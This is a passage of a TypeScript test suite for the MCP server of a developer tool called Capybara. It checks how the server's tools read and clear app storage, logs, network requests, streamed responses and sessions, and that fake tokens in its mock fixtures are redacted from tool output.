    expect(tools.map((tool) => tool.name)).not.toContain('set_performance_conditions');
    expect(tools.map((tool) => tool.name)).not.toContain('send_request');
    expect(tools.map((tool) => tool.name).filter((name) => name.includes('mock'))).toEqual(['list_mocks']);
    expect(tools.every((tool) => tool.annotations?.readOnlyHint)).toBe(true);
    expect(client.getInstructions()).not.toContain('set_storage');
  });

  it('sets, removes and clears storage keys through the app, but not in a store it can only read', async () => {
    const { call } = await ready();
    storageWrites.length = 0;
    expect(await call('set_storage', { adapter: 'localStorage', key: 'theme', value: 'light' })).toEqual({
      isError: false,
      text: 'Shop (session web-1) · localStorage: set theme (5 B).',
    });
    expect((await call('remove_storage', { adapter: 'localStorage', key: 'nope' })).text).toBe(
      'Shop (session web-1) · localStorage has no key nope; nothing was removed.',
    );
    expect((await call('remove_storage', { adapter: 'localStorage', key: 'theme' })).text).toBe('Shop (session web-1) · localStorage: removed theme.');
    expect((await call('clear_storage', { adapter: 'localStorage' })).text).toBe('Shop (session web-1) · localStorage: cleared 3 keys.');
    expect(await call('set_storage', { adapter: 'readings', key: 'a', value: 'b' })).toEqual({ isError: true, text: 'Readings is read-only. Read through Metro.' });
    expect((await call('clear_storage', { adapter: 'cookies' })).text).toBe('Shop (session web-1) has no store cookies. Its stores: localStorage, readings.');
    expect(storageWrites).toEqual([
      { method: 'set', params: { adapter: 'localStorage', key: 'theme', value: 'light' } },
      { method: 'remove', params: { adapter: 'localStorage', key: 'theme' } },
      { method: 'clear', params: { adapter: 'localStorage' } },
    ]);
  });

  it('acts on a query as the State tab does', async () => {
    const { call } = await ready();
    queryActions.length = 0;
    const where = 'Shop (session web-1) · queries (TanStack Query, tanstack-query:1)';
    expect((await call('act_on_query', { key: '["todos"]', op: 'refetch' })).text).toBe(`${where}: refetched ["todos"].`);
    expect((await call('act_on_query', { key: '["feed"]', op: 'invalidate' })).text).toBe(`${where}: It is already fetching.`);
    expect(await call('act_on_query', { key: '["todos"]', op: 'reset' })).toEqual({
      isError: true,
      text: 'queries (TanStack Query, tanstack-query:1) cannot reset an entry; it can refetch, invalidate.',
    });
    expect(await call('act_on_query', { key: 'addTodo', op: 'refetch' })).toEqual({ isError: true, text: 'addTodo is a mutation, which has nothing to refetch.' });
    expect((await call('act_on_query', { key: '["todos"]', op: 'refetch', store: 'shop' })).text).toBe('shop (Redux, redux:1) is not a TanStack Query or SWR cache.');
    expect(queryActions).toEqual([
      { store: 'tanstack-query:1', key: '["todos"]', op: 'refetch' },
      { store: 'tanstack-query:1', key: '["feed"]', op: 'invalidate' },
    ]);
  });

  it('clears what Capybara recorded for an app, and removes the app once it is gone', async () => {
    // Started before web-1, so the other tests keep reading web-1 by default.
    const temp = await otherApp({ id: 'web-4', appName: 'Temp', platform: 'web', sdk: { name: 'test', version: '0' }, startedAt: 0, plugins: ['console', 'state'] }, [
      { seq: 1, ts: 1_700_000_000_000, kind: 'log', payload: { level: 'log', source: 'console', args: ['hello'] } },
      { seq: 2, ts: 1_700_000_000_001, kind: 'state.store', payload: { store: { id: 'zustand:1', library: 'zustand', label: 'tabs', via: 'subscribe', actions: false } } },
      { seq: 3, ts: 1_700_000_000_002, kind: 'state.change', payload: { store: 'zustand:1', rev: 1, cause: 'set', ops: [{ op: 'set', path: ['tab'], prev: 'a', value: 'b' }] } },
      { seq: 4, ts: 1_700_000_000_003, kind: 'network.request', payload: { id: 'tr1', initiator: 'fetch', method: 'GET', url: 'http://api.test/tabs', headers: {} } },
      { seq: 5, ts: 1_700_000_000_004, kind: 'log', payload: { level: 'log', source: 'console', args: ['again'] } },
    ]);
    const { call } = await connect();
    await until(() => call('get_state_actions', { session: 'web-4' }), ({ text }) => text.includes('1 of 1 changes match'));
    expect((await call('clear_session', { session: 'web-4', scope: 'state' })).text).toBe(
      'Cleared the state changes recorded for Temp (session web-4); the stores stay, and their current state can still be read.',
    );
    expect((await call('get_state_actions', { session: 'web-4' })).text).toBe('Temp (session web-4): no state changes recorded.');
    expect((await call('get_logs', { session: 'web-4' })).text).toContain('2 of 2 log entries match.');
    expect((await call('clear_session', { session: 'web-4', scope: 'logs' })).text).toBe(
      'Cleared the logs recorded for Temp (session web-4); requests, state changes and performance entries stay.',
    );
    expect((await call('get_logs', { session: 'web-4' })).text).toContain('0 of 0 log entries match.');
    expect((await call('get_network', { session: 'web-4' })).text).toContain('tr1');
    expect((await call('clear_session', { session: 'web-4', scope: 'network' })).text).toMatch(/^Cleared the requests and WebSocket messages recorded for Temp \(session web-4\); WebSocket connections still open stay/);
    expect((await call('get_network', { session: 'web-4' })).text).not.toContain('tr1');
    temp.send(JSON.stringify({ t: 'events', events: [{ seq: 6, ts: 1_700_000_000_005, kind: 'log', payload: { level: 'log', source: 'console', args: ['hello'] } }] }));
    await until(() => call('get_logs', { session: 'web-4' }), ({ text }) => text.includes('1 of 1 log entries match.'));
    expect((await call('clear_session', { session: 'web-4' })).text).toBe(
      'Cleared the logs, requests, WebSocket messages, state changes and performance entries recorded for Temp (session web-4).',
    );
    expect((await call('get_logs', { session: 'web-4' })).text).toContain('0 of 0 log entries match.');
    expect(await call('remove_session', { session: 'web-4' })).toEqual({
      isError: true,
      text: 'Temp (session web-4) is connected, and only disconnected sessions can be removed. clear_session clears what it recorded.',
    });
    temp.close();
    await until(() => call('get_logs', { session: 'web-4' }), ({ text }) => text.includes('disconnected'));
    expect((await call('remove_session', { session: 'web-4' })).text).toBe('Removed Temp (session web-4, disconnected).');
    expect((await call('get_logs', { session: 'web-4' })).text).toMatch(/^There is no session web-4\./);
  });

  it('names GraphQL operations and JSON-RPC methods, and the errors they answer with under status 200', async () => {
    const at = 1_700_000_100_000;
    const call = (seq: number, id: string, body: object) => ({
      seq,
      ts: at + seq,
      kind: 'network.request',
      payload: { id, initiator: 'fetch', method: 'POST', url: 'http://api.test/graphql', headers: {}, body: { kind: 'text', text: JSON.stringify(body), contentType: 'application/json' } },
    });
    const answer = (seq: number, id: string, body: object) => ({
      seq,
      ts: at + seq,
      kind: 'network.response',
      payload: { id, status: 200, headers: {}, duration: 12, body: { kind: 'text', text: JSON.stringify(body), contentType: 'application/json' } },
    });
    const gql = await otherApp({ id: 'gql-1', appName: 'Graph', platform: 'web', sdk: { name: 'test', version: '0' }, startedAt: 0 }, [
      call(1, 'g1', { operationName: 'GetUser', query: 'query GetUser { me { email } }', variables: { token: 'secret-token-value' } }),
      answer(2, 'g1', { data: { me: null }, errors: [{ message: 'Not signed in', path: ['me'] }] }),
      call(3, 'g2', { query: 'mutation { addItem(id: 1) { id } }' }),
      answer(4, 'g2', { data: { addItem: { id: 1 } } }),
      call(5, 'r1', { jsonrpc: '2.0', id: 7, method: 'tools/list' }),
    ]);
    const { call: tool } = await connect();
    const list = await until(() => tool('get_network', { session: 'gql-1' }), ({ text }) => text.includes('3 of 3'));
    expect(list.text).toContain('http://api.test/graphql  [query GetUser]  ← 1 GraphQL error: Not signed in (at me)');
    expect(list.text).toContain('http://api.test/graphql  [mutation { addItem }]');
    expect(list.text).toContain('http://api.test/graphql  [tools/list]');
    expect((await tool('get_network', { session: 'gql-1', search: 'GetUser' })).text).toContain('1 of 3');
    expect((await tool('get_network', { session: 'gql-1', errors: true })).text).toContain('1 of 3');
    const detail = await tool('get_request', { session: 'gql-1', id: 'g1' });
    expect(detail.text).toContain('Operation: query GetUser (GraphQL)\nGraphQL errors under status 200:\n  - Not signed in (at me)');
    expect(detail.text).not.toContain('secret-token-value');
    gql.close();
    await until(() => tool('list_sessions'), ({ text }) => !/gql-1: Graph.*· connected/.test(text));
    await tool('remove_session', { session: 'gql-1' });
  });

  it('reads streamed answers and EventSources, event by event, with the answer put together', async () => {
    const at = 1_700_000_200_000;
    const event = (seq: number, kind: string, payload: object, delay = 0) => ({ seq, ts: at + seq * 100 + delay, kind, payload });
    const sse = (name: string, data: object) => `event: ${name}\ndata: ${JSON.stringify(data)}\n\n`;
    const delta = (text: string) => sse('content_block_delta', { type: 'content_block_delta', index: 0, delta: { type: 'text_delta', text } });
    const app = await otherApp({ id: 'ai-1', appName: 'Chat', platform: 'web', sdk: { name: 'test', version: '0' }, startedAt: 0 }, [
      event(1, 'network.request', { id: 's1', initiator: 'fetch', method: 'POST', url: 'http://api.test/v1/messages', headers: {} }),
      event(2, 'network.response', { id: 's1', status: 200, headers: { 'content-type': 'text/event-stream' }, duration: 100, streaming: true }),
      event(3, 'network.chunk', { id: 's1', text: sse('message_start', { type: 'message_start' }) + delta('Hello'), size: 150 }),
      event(4, 'network.chunk', { id: 's1', text: delta(' sk_live_1234567890abcdef'), size: 90 }),
      event(5, 'network.response', { id: 's1', status: 200, headers: { 'content-type': 'text/event-stream' }, duration: 100, body: { kind: 'stream', summary: 'Event stream', size: 240 }, cut: { reason: 'cancelled', message: 'stop', after: 450 } }),
      event(6, 'sse.connect', { id: 'e1', url: 'http://api.test/updates?token=abc' }),
      event(7, 'sse.open', { id: 'e1', duration: 20 }),
      event(8, 'sse.events', { id: 'e1', events: [{ event: 'price', data: '{"p":1}', lastEventId: '4', at: at + 800 }] }),
      event(9, 'network.request', { id: 'b1', initiator: 'beacon', method: 'POST', url: 'http://api.test/collect', headers: {}, oneWay: true, queued: false }),
    ]);
    const { call: tool } = await connect();
    const list = await until(() => tool('get_network', { session: 'ai-1' }), ({ text }) => text.includes('3 of 3'));
    expect(list.text).toContain('http://api.test/v1/messages  ← stream of 3 events, cut after 450 ms: the app stopped reading');
    expect(list.text).toMatch(/not queued.*beacon.*http:\/\/api\.test\/collect {2}← a beacon: no response/);
    expect((await tool('get_network', { session: 'ai-1', type: 'stream' })).text).toContain('2 of 3');
    expect((await tool('get_network', { session: 'ai-1', errors: true })).text).toContain('1 of 3');

    const detail = await tool('get_request', { session: 'ai-1', id: 's1' });
    expect(detail.text).toContain('Stream: 3 server-sent events, 240 B, the first after 200 ms, longest wait 100 ms.\nIt was cut after 450 ms: the app stopped reading.');
    expect(detail.text).toContain('#2 +200 ms content_block_delta  {"type":"content_block_delta"');
    expect(detail.text).toContain('Answer put together from its text deltas (Anthropic Messages):\n  Hello ');
    expect(detail.text).not.toContain('sk_live_1234567890abcdef');
    expect(detail.text).not.toContain('Response body');

    const stream = await tool('get_stream', { session: 'ai-1', id: 's1', label: 'content_block_delta' });
    expect(stream.text).toContain('2 of 3 events kept match.');
    expect(stream.text).toContain('#3 +300 ms content_block_delta');
    expect(stream.text).not.toContain('Answer put together');
    expect((await tool('get_stream', { session: 'ai-1', id: 'e1' })).text).toContain('#1 +200 ms price id 4  {"p":1}');
    expect((await tool('get_stream', { session: 'ai-1', id: 'b1' })).text).toContain('b1 has no streamed body; get_request reads it.');
    expect((await tool('get_websocket', { session: 'ai-1', id: 's1' })).text).toContain('s1 is a stream; get_stream reads its events.');
    app.close();
    await until(() => tool('list_sessions'), ({ text }) => !/ai-1: Chat.*· connected/.test(text));
    await tool('remove_session', { session: 'ai-1' });
  });

  it("says React Native's images are not recorded, and checks an image's URL from this computer", async () => {
    const images = http.createServer((_req, res) => {
      res.writeHead(403, { 'Content-Type': 'application/xml' }).end('<Error><Code>AccessDenied</Code><Message>Request has expired</Message></Error>');
    });
    await new Promise<void>((resolve) => images.listen(0, '127.0.0.1', resolve));
    const url = `http://127.0.0.1:${(images.address() as { port: number }).port}/avatars/7.png?signature=abc`;
    const app = await otherApp({ id: 'rn-img', appName: 'Native', platform: 'ios', sdk: { name: '@capybara-devtools/react-native', version: '0.10.0' }, startedAt: 0 }, [
      { seq: 1, ts: 1_700_000_300_000, kind: 'network.request', payload: { id: 'r1', initiator: 'fetch', method: 'GET', url: 'http://api.test/me', headers: {} } },
    ]);
    const { call: tool } = await connect();
    const none = await until(() => tool('get_network', { session: 'rn-img', type: 'image' }), ({ text }) => text.includes('0 of 1'));
    expect(none.text).toContain("No images: React Native's <Image> loads in native code, which records none of them. diagnose_request with url");
    expect((await tool('get_network', { session: 'rn-img' })).text).toContain("Not listed: images React Native's <Image> loads in native code");
    const checked = await tool('diagnose_request', { session: 'rn-img', url });
    expect(checked.isError).toBe(false);
    expect(checked.text).toContain('Verdict: status. It answers 403 Forbidden from this computer too');
    expect(checked.text).toContain('• Body: <Error><Code>AccessDenied</Code><Message>Request has expired</Message></Error>');
    expect((await tool('diagnose_request', { session: 'rn-img' })).text).toBe('Pass the id of a request from get_network, or a url to check.');

    // With the SDK's image watcher, <Image> loads show as rows of their own.
    const at = 1_700_000_400_000;
    const watched = await otherApp({ id: 'rn-img2', appName: 'Native', platform: 'android', sdk: { name: '@capybara-devtools/react-native', version: '0.10.0' }, startedAt: 0, plugins: ['network', 'images'] }, [
      { seq: 1, ts: at, kind: 'network.request', payload: { id: 'i1', initiator: 'image', method: 'GET', url: 'http://cdn.test/a.png', headers: {}, observed: 'events' } },
      { seq: 2, ts: at + 40, kind: 'network.response', payload: { id: 'i1', status: 0, headers: {}, duration: 40, loaded: true, body: { kind: 'binary', summary: 'Image 4×4' } } },
      { seq: 3, ts: at + 50, kind: 'network.request', payload: { id: 'i2', initiator: 'image', method: 'GET', url, headers: {}, observed: 'events' } },
      { seq: 4, ts: at + 80, kind: 'network.error', payload: { id: 'i2', message: 'Unexpected HTTP code Response{protocol=http/1.1, code=403, message=Forbidden}', duration: 30, status: 403 } },
    ]);
    const list = await until(() => tool('get_network', { session: 'rn-img2', type: 'image' }), ({ text }) => text.includes('2 of 2'));
    expect(list.text).toMatch(/i1 .* loaded .* image +http:\/\/cdn\.test\/a\.png/);
    expect(list.text).toMatch(/i2 .* 403 .* ← Unexpected HTTP code/);
    expect(list.text).not.toContain('Not listed');
    expect(list.text).toContain("Only images <Image> failed to load are listed, from its error events: the SDK does not record those that load unless init() has network: { images: 'all' }.");
    expect((await tool('get_request', { session: 'rn-img2', id: 'i2' })).text).toContain("React Native's native code loaded this image, so Capybara saw it only through the <Image>'s events");
    expect((await tool('diagnose_request', { session: 'rn-img2', id: 'i2' })).text).toContain('Verdict: status. It answers 403 Forbidden from this computer too');
    watched.close();
    app.close();
    await new Promise((resolve) => images.close(resolve));
    await until(() => tool('list_sessions'), ({ text }) => !/rn-img2?: Native.*· connected/.test(text));
    await tool('remove_session', { session: 'rn-img' });
    await tool('remove_session', { session: 'rn-img2' });
  });

  it('reloads an app that runs an SDK able to, and reads the session it comes back as', async () => {
    const info = { appName: 'Reloader', platform: 'web', sdk: { name: '@capybara-devtools/web', version: '0.10.0' }, startedAt: 0, userAgent: 'test', plugins: ['console', 'app'] };
    const first = await otherApp({ ...info, id: 'reload-1' });
    let second: WebSocket | undefined;
    first.on('message', (data) => {
      const message = JSON.parse(String(data));
      if (message.t !== 'command' || message.plugin !== 'app') return;
      first.send(JSON.stringify({ t: 'result', id: message.id, ok: true, result: { reloading: true } }));
      // As a page does: the old one goes, then the new one connects.
      setTimeout(() => {
        first.close();
        void otherApp({ ...info, id: 'reload-2' }).then((socket) => (second = socket));
      }, 30);
    });
    const { call } = await connect();
    await until(() => call('list_sessions'), ({ text }) => text.includes('reload-1'));
    const reloaded = await call('reload_app', { session: 'reload-1' });
    expect(reloaded.text).toMatch(/^Reloaded Reloader \(session reload-1\): it connected again after \d+ ms as Reloader \(session reload-2\), which tools without a session now read\.$/);

    // An SDK that cannot, and an app read without one.
    expect(await call('reload_app', { session: 'web-1' })).toEqual({
      isError: true,
      text: 'Shop (session web-1) runs test 0, which cannot be reloaded from Capybara. Its latest version can.',
    });
    const metro = await otherApp({ id: 'metro-9', appName: 'Native', platform: 'ios', sdk: { name: 'metro', version: '0' }, startedAt: 0 });
    await until(() => call('list_sessions'), ({ text }) => text.includes('metro-9'));
    expect((await call('reload_app', { session: 'metro-9' })).text).toBe(
      'Native (session metro-9) is read through Metro, without the Capybara SDK, so Capybara cannot reload it. Ask the user to reload it.',
    );
    for (const socket of [second, metro]) socket?.close();
    await until(() => call('list_sessions'), ({ text }) => !/reload-2: Reloader.*· connected/.test(text) && !/metro-9: Native.*· connected/.test(text));
    for (const id of ['reload-1', 'reload-2', 'metro-9']) await call('remove_session', { session: id });
  });

  it('does not ask a server that would clear everything to clear one part', async () => {
    // A Capybara from before 0.10, which clears everything for a scope it does not know.
    const { WebSocketServer } = await import('ws');
    const old = new WebSocketServer({ port: 0, host: '127.0.0.1' });
    await new Promise((resolve) => old.once('listening', resolve));
    const received: unknown[] = [];
    old.on('connection', (socket) => {
      socket.on('message', (data) => received.push(JSON.parse(String(data))));
      socket.send(JSON.stringify({
        t: 'init',
        server: { version: '0.9.0', port: 0, addresses: [] },
        sessions: [{ info: { id: 'old-1', appName: 'Old', platform: 'web', sdk: { name: 'test', version: '0' }, startedAt: 1 }, connected: true, lastSeen: 1, eventCount: 0 }],
      }));
    });
    closers.push(() => {
      for (const socket of old.clients) socket.terminate();
      return new Promise((resolve) => old.close(resolve));
    });
    const { call } = await connect({ port: (old.address() as AddressInfo).port });
    const result = await call('clear_session', { session: 'old-1', scope: 'logs' });
    expect(result.isError).toBe(true);
    expect(result.text).toMatch(/^The Capybara running \(0\.9\.0\) clears logs and requests only together with everything else, and nothing was cleared\./);
    expect(received.filter((message) => (message as { t: string }).t === 'clear')).toEqual([]);
  });

  it('says how to add Capybara to an app, without Capybara running', async () => {
    const closed = http.createServer();
    await new Promise<void>((resolve) => closed.listen(0, '127.0.0.1', resolve));
    const free = (closed.address() as AddressInfo).port;
    await new Promise((resolve) => closed.close(resolve));
    const dir = mkdtempSync(join(tmpdir(), 'capybara-mcp-'));
    closers.push(() => rmSync(dir, { recursive: true, force: true }));
    writeFileSync(join(dir, 'package.json'), JSON.stringify({ name: 'shop', dependencies: { vite: '*' } }));
    const { client, call } = await connect({ port: free });

    const result = await call('get_setup_guide', { projectDir: dir });
    expect(result.isError).toBe(false);
    expect(result.text).toContain('# Add Capybara to shop');
    expect(result.text).toContain('Call list_sessions');

    const { prompts } = await client.listPrompts();
    expect(prompts.map((prompt) => prompt.name)).toEqual(['setup']);
    const prompt = await client.getPrompt({ name: 'setup', arguments: { folder: 'apps/web' } });
    expect(prompt.messages[0]!.content).toEqual({
      type: 'text',
      text: 'Set up Capybara in the app in apps/web: call get_setup_guide with projectDir apps/web, make the changes it lists, then check with list_sessions that the app connects.',
    });
  });

  it('reads what a server did to answer a page’s request, across their two sessions', async () => {
    const at = Date.now();
    const origin = 'http://localhost:3000';
    const e = (seq: number, ms: number, kind: string, payload: object) => ({ seq, ts: at + ms, kind, payload });
    const node = await otherApp({ id: 'next-1', appName: 'Shop', platform: 'node', sdk: { name: '@capybara-devtools/node', version: '1' }, startedAt: at + 50_000, serves: [origin], root: '/app' }, [
      e(1, 2, 'network.request', { id: 's0', initiator: 'other', method: 'GET', url: `${origin}/cart`, headers: {}, incoming: true }),
      e(2, 3, 'network.server', { id: 's0', handler: { kind: 'page', route: '/cart' } }),
      e(3, 90, 'network.response', { id: 's0', status: 200, headers: {}, duration: 88, headersAt: 70 }),
      e(4, 1_003, 'network.request', { id: 's1', initiator: 'other', method: 'POST', url: `${origin}/cart`, headers: {}, incoming: true }),
      e(5, 1_004, 'network.server', { id: 's1', handler: { kind: 'action', name: 'reserve', route: '/cart', file: 'app/actions.ts' } }),
      e(6, 1_005, 'log', { level: 'log', source: 'console', args: ['Reserving', { sku: 'gone', token: 'sk-live-1234567890abcdef' }], during: 's1' }),
      e(7, 1_006, 'network.request', { id: 's2', initiator: 'fetch', method: 'GET', url: 'http://stock.test/gone?token=sk-live-1234567890abcdef', headers: {}, during: 's1' }),
      e(8, 1_046, 'network.response', { id: 's2', status: 404, headers: {}, duration: 40 }),
      e(9, 1_046, 'network.server', { id: 's2', cache: { status: 'skip', reason: 'cache: no-store' } }),
      e(10, 1_047, 'log', { level: 'error', source: 'uncaught', args: [{ $t: 'error', name: 'Error', message: 'gone', stack: 'Error: gone\n    at reserve (app/actions.ts:11:3)' }], during: 's1' }),
      e(11, 1_060, 'network.response', { id: 's1', status: 200, headers: {}, duration: 57 }),
    ]);
    const page = await otherApp({ id: 'page-1', appName: 'Shop', platform: 'web', sdk: { name: '@capybara-devtools/web', version: '1' }, startedAt: at + 40_000, url: `${origin}/cart`, plugins: ['performance'] }, [
      e(1, 0, 'perf.env', { source: 'sdk', timeOrigin: at }),
      e(2, 0, 'perf.navigation', { id: 1, type: 'navigate', url: `${origin}/cart`, start: 0, serverId: 's0' }),
      e(3, 1_000, 'network.request', { id: 'p1', initiator: 'fetch', method: 'POST', url: `${origin}/cart`, headers: {} }),
      e(4, 1_064, 'network.response', { id: 'p1', status: 200, headers: { 'server-timing': 'db;dur=3, capy;desc="s1"' }, duration: 64 }),
    ]);
    try {
      const { call } = await connect();
      const list = await until(() => call('list_sessions'), ({ text }) => /next-1.* 11 events/.test(text) && /page-1.* 4 events/.test(text));
      expect(list.text).toMatch(/next-1: Shop \(node\).*a server at http:\/\/localhost:3000, of page-1/);
      expect(list.text).toMatch(/page-1: .*served by next-1/);
      // Started later, the server still is not what a question without a session is about.
      expect((await call('get_network')).text).toContain('session page-1');

      const { text } = await call('get_request', { session: 'page-1', id: 'p1' });
      expect(text).toContain('On the server (session next-1, request id s1): server action reserve on /cart, in app/actions.ts.');
      expect(text).toContain('It answered after 57 ms of the 64 ms the page waited.');
      expect(text).toMatch(/\+2 ms {2}log {2}Reserving .*\(log 6\)\n {2}\+3 ms {2}request {2}✗ GET stock\.test\/gone.* · 404 after 40 ms {2}\(id s2\)/);
      expect(text).toContain('at reserve (app/actions.ts:11:3)');
      expect(text).not.toContain('sk-live-1234567890abcdef');

      expect((await call('get_request', { session: 'next-1', id: 's1' })).text).toContain('Answered by server action reserve on /cart, in app/actions.ts after 57 ms.');
      expect((await call('get_request', { session: 'next-1', id: 's2' })).text).toContain('Made while answering request s1.');
      const asked = await call('get_network', { session: 'next-1', type: 'incoming' });
      expect(asked.text).toContain('2 of 3 requests match');
      expect(asked.text).toContain('{asked of this server: server action reserve}');
      expect((await call('get_logs', { session: 'next-1' })).text).toContain('[request s1]');

      const moment = await call('get_moment', { session: 'page-1', request: 'p1' });
      expect(moment.text).toMatch(/\[server\] Reserving .*\[same request\] \(log 6 in session next-1\)/);
      expect((await call('get_performance', { session: 'page-1' })).text).toContain('On the server: page /cart answered after 70 ms');
      expect((await call('get_performance', { session: 'next-1' })).text).toContain('this is a server');
    } finally {
      node.terminate();
      page.terminate();
    }
  });
});
